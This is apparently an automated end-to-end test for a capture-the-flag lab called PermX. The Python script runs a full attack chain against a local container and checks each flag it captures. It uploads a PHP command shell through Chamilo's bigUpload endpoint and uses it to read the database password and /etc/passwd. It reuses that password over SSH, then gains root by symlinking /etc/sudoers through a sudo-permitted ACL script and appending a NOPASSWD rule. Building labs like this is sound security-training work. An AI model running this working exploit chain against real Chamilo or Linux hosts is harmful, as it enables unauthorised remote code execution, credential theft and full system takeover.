#!/usr/bin/env python3
"""Independent PermX player E2E.

Runs as an unprivileged external client (for example nobody in a Kali attacker
container) and only talks to the target's published HTTP and SSH ports.
"""
from __future__ import annotations

import json
import os
import re
import sys
import time
import uuid
from pathlib import Path
from urllib.parse import urlparse

import paramiko
import requests

LAB = Path(__file__).resolve().parents[1]
MANIFEST = json.loads((LAB / "flags/releases/0.1.0.json").read_text(encoding="utf-8"))
FLAGS = MANIFEST["flags"]

MODE = os.environ.get("PERMX_MODE", "web").strip().lower()
if MODE not in {"web", "user", "root"}:
    raise SystemExit(f"Unsupported PERMX_MODE: {MODE}")

HTTP_HOST = os.environ.get("PERMX_HTTP_HOST", "127.0.0.1")
HTTP_PORT = int(os.environ.get("PERMX_HTTP_PORT", "18080"))
SSH_HOST = os.environ.get("PERMX_SSH_HOST", "127.0.0.1")
SSH_PORT = int(os.environ.get("PERMX_SSH_PORT", "12222"))
BASE_URL = f"http://{HTTP_HOST}:{HTTP_PORT}"

session = requests.Session()
session.trust_env = False


def require(condition: bool, message: str) -> None:
    if not condition:
        raise SystemExit(f"[permx-player:{MODE}] {message}")


def request(method: str, path: str, host: str | None = None, **kwargs) -> requests.Response:
    headers = dict(kwargs.pop("headers", {}))
    if host is not None:
        headers["Host"] = host
    return session.request(method, BASE_URL + path, headers=headers, timeout=20, **kwargs)


def discover_sites() -> tuple[str, str, str]:
    """Start from the bare IP entry and derive the company domain from 302."""
    response = request("GET", "/", allow_redirects=False)
    require(response.status_code == 302, f"default vhost returned {response.status_code}, expected 302")
    location = response.headers.get("Location", "")
    require(location.startswith("http://"), f"default vhost Location is unexpected: {location!r}")
    domain = (urlparse(location).hostname or "").strip()
    require(domain.endswith(".trytopwn.test"), f"unexpected training domain: {domain!r}")

    base = request("GET", "/", host=domain, allow_redirects=False)
    require(base.status_code == 200, f"base site {domain} returned {base.status_code}")
    require("PermX" in base.text, "base site does not look like PermX")

    found: dict[str, requests.Response] = {}
    for label in ("www", "lms", "campus", "portal", "learn"):
        host = f"{label}.{domain}"
        probe = request("GET", "/", host=host, allow_redirects=False)
        if probe.status_code == 200:
            found[label] = probe

    require("www" in found, "www vhost was not discovered")
    require("lms" in found, "lms vhost was not discovered")
    require(found["www"].text == base.text, "www vhost does not serve the same static website as the base domain")
    require("PermX Online Campus" in found["lms"].text, "lms vhost is not the Chamilo campus portal")
    require('action="/login.php"' in found["lms"].text, "lms portal is missing the sign-in form")
    return domain, f"www.{domain}", f"lms.{domain}"


def exploit_bigupload(lms_host: str, expected_www_flag: str) -> tuple[requests.Session, str, str, str]:
    readme = request("GET", "/README.md", host=lms_host)
    require(readme.status_code == 200 and "Chamilo 1.11.x" in readme.text, "LMS README.md was not accessible")

    filename = f"permx_e2e_{uuid.uuid4().hex[:12]}.php"
    payload = b'<?php header("Content-Type: text/plain"); echo "PERMX_RCE:"; if (isset($_GET["c"])) { passthru($_GET["c"]); } ?>'
    endpoint = "/main/inc/lib/javascript/bigupload/inc/bigUpload.php"
    upload = request(
        "POST",
        endpoint,
        host=lms_host,
        params={"action": "post-unsupported"},
        files={"bigUploadFile": (filename, payload, "application/x-php")},
        allow_redirects=False,
    )
    require(upload.status_code == 200, f"upload endpoint returned HTTP {upload.status_code}: {upload.text[:300]}")
    require("File upload successful" in upload.text, f"upload did not report success: {upload.text[:300]!r}")

    shell_path = f"/main/inc/lib/javascript/bigupload/files/{filename}"
    shell_url = BASE_URL + shell_path

    def run(cmd: str) -> str:
        response = session.get(
            shell_url,
            params={"c": cmd},
            headers={"Host": lms_host},
            timeout=20,
        )
        require(response.status_code == 200, f"uploaded PHP shell returned HTTP {response.status_code}: {response.text[:200]}")
        require(response.text.startswith("PERMX_RCE:"), f"uploaded PHP shell response was unexpected: {response.text[:200]!r}")
        return response.text[len("PERMX_RCE:"):]

    identity = run("id")
    require("uid=33(www-data)" in identity or "www-data" in identity, f"Web execution identity is not www-data: {identity!r}")

    flag_output = run("cat /var/www/.private/service.flag").strip()
    match = re.search(r"TTP\{[^}\r\n]+\}", flag_output)
    require(bool(match), f"could not read www-data Flag: {flag_output!r}")
    require(match.group(0) == expected_www_flag, f"www-data Flag mismatch: {match.group(0)!r}")

    config = run("cat /var/www/chamilo/app/config/configuration.php")
    password_match = re.search(r"'db_password'\s*=>\s*'([^']+)'", config)
    require(bool(password_match), "Chamilo configuration did not disclose db_password")
    password = password_match.group(1)

    passwd = run("cat /etc/passwd")
    uid1000 = re.findall(r"^([A-Za-z0-9_-]+):x:1000:1000:[^:]*:([^:]+):", passwd, flags=re.M)
    require(bool(uid1000), "could not enumerate the UID 1000 host account from /etc/passwd")
    username, home = uid1000[0]

    print(f"[permx-player:{MODE}] Web stage acquired www-data execution and Flag; host account discovered: {username}")
    return session, username, home, password


def connect_ssh(username: str, password: str) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    last_error: Exception | None = None
    for attempt in range(1, 16):
        try:
            client.connect(
                hostname=SSH_HOST,
                port=SSH_PORT,
                username=username,
                password=password,
                look_for_keys=False,
                allow_agent=False,
                timeout=15,
                banner_timeout=15,
                auth_timeout=15,
            )
            return client
        except Exception as error:  # noqa: BLE001 - retry transient startup/banner issues only
            last_error = error
            try:
                client.close()
            except Exception:  # noqa: BLE001
                pass
            time.sleep(2)
    raise SystemExit(f"[permx-player:{MODE}] SSH login as {username} failed: {last_error}")


def ssh_exec(client: paramiko.SSHClient, command: str, timeout: int = 20) -> tuple[int, str, str]:
    _, stdout, stderr = client.exec_command(command, timeout=timeout)
    out = stdout.read().decode("utf-8", "replace")
    err = stderr.read().decode("utf-8", "replace")
    code = stdout.channel.recv_exit_status()
    return code, out, err


def verify_user_stage(client: paramiko.SSHClient, username: str, home: str, expected_user_flag: str) -> None:
    code, out, err = ssh_exec(client, "id -un")
    require(code == 0 and out.strip() == username, f"SSH identity mismatch: {out!r} {err!r}")

    code, out, err = ssh_exec(client, f"cat {home}/user.txt")
    require(code == 0, f"could not read {home}/user.txt: {err!r}")
    user_flag = out.strip()
    require(user_flag == expected_user_flag, f"User Flag mismatch: {user_flag!r}")

    code, _, _ = ssh_exec(client, "test ! -r /root/root.txt")
    require(code == 0, "ordinary user can unexpectedly read /root/root.txt")

    code, out, err = ssh_exec(client, "sudo -n -l")
    require(code == 0 and "/opt/acl.sh" in out, f"sudo rule for /opt/acl.sh is missing: {out!r} {err!r}")
    print(f"[permx-player:{MODE}] User stage obtained {username} SSH access and exact User Flag.")


def exploit_root(client: paramiko.SSHClient, expected_root_flag: str) -> None:
    symlink = "/home/mtz/.permx_sudoers_link"
    deadline = time.monotonic() + 210
    last_detail = ""
    attempt = 0
    while time.monotonic() < deadline:
        attempt += 1
        # Refuse to be tricked by a stale link after the cleanup job has run.
        prep_cmd = (
            f"ln -sfn /etc/sudoers {symlink} && "
            f"sudo -n /opt/acl.sh mtz rwx {symlink} && "
            "if ! grep -qF 'mtz ALL=(ALL:ALL) NOPASSWD: ALL' /etc/sudoers 2>/dev/null; then "
            "printf '\\nmtz ALL=(ALL:ALL) NOPASSWD: ALL\\n' >> /etc/sudoers; fi"
        )
        code, out, err = ssh_exec(client, prep_cmd)
        if code == 0:
            code, out, err = ssh_exec(client, "sudo -n sh -c 'id -u; cat /root/root.txt'")
            if code == 0:
                lines = [line.strip() for line in out.splitlines() if line.strip()]
                match = re.search(r"TTP\{[^}\r\n]+\}", out)
                if lines and lines[0] == "0" and match:
                    require(match.group(0) == expected_root_flag, f"Root Flag mismatch: {match.group(0)!r}")
                    print(f"[permx-player:{MODE}] Root stage reached uid 0 through /opt/acl.sh on attempt {attempt} and read the exact Root Flag.")
                    return
                last_detail = f"unexpected root command output: {out!r}"
            else:
                last_detail = f"sudo root command failed rc={code}: {err.strip()!r}"
        else:
            last_detail = f"helper preparation failed rc={code}: {out.strip()!r} {err.strip()!r}"
        # The cleanup job runs every three minutes; if it raced this attempt,
        # keep retrying until the next window opens.
        time.sleep(2)
    raise SystemExit(f"[permx-player:{MODE}] root escalation did not succeed before deadline: {last_detail}")


def main() -> None:
    print(f"[permx-player:{MODE}] Starting from external HTTP entry {BASE_URL} (euid={os.geteuid()})")
    _, _, lms_host = discover_sites()
    _, username, home, password = exploit_bigupload(lms_host, FLAGS["www_data"])
    if MODE == "web":
        print("[permx-player:web] PASS: Web Challenge finished at the www-data Flag boundary.")
        return

    ssh = connect_ssh(username, password)
    try:
        verify_user_stage(ssh, username, home, FLAGS["user"])
        if MODE == "user":
            print("[permx-player:user] PASS: User Challenge finished at the User Flag boundary.")
            return
        if MODE == "root":
            exploit_root(ssh, FLAGS["root"])
            print("[permx-player:root] PASS: Root Challenge finished at the Root Flag boundary.")
            return
    finally:
        ssh.close()


if __name__ == "__main__":
    main()
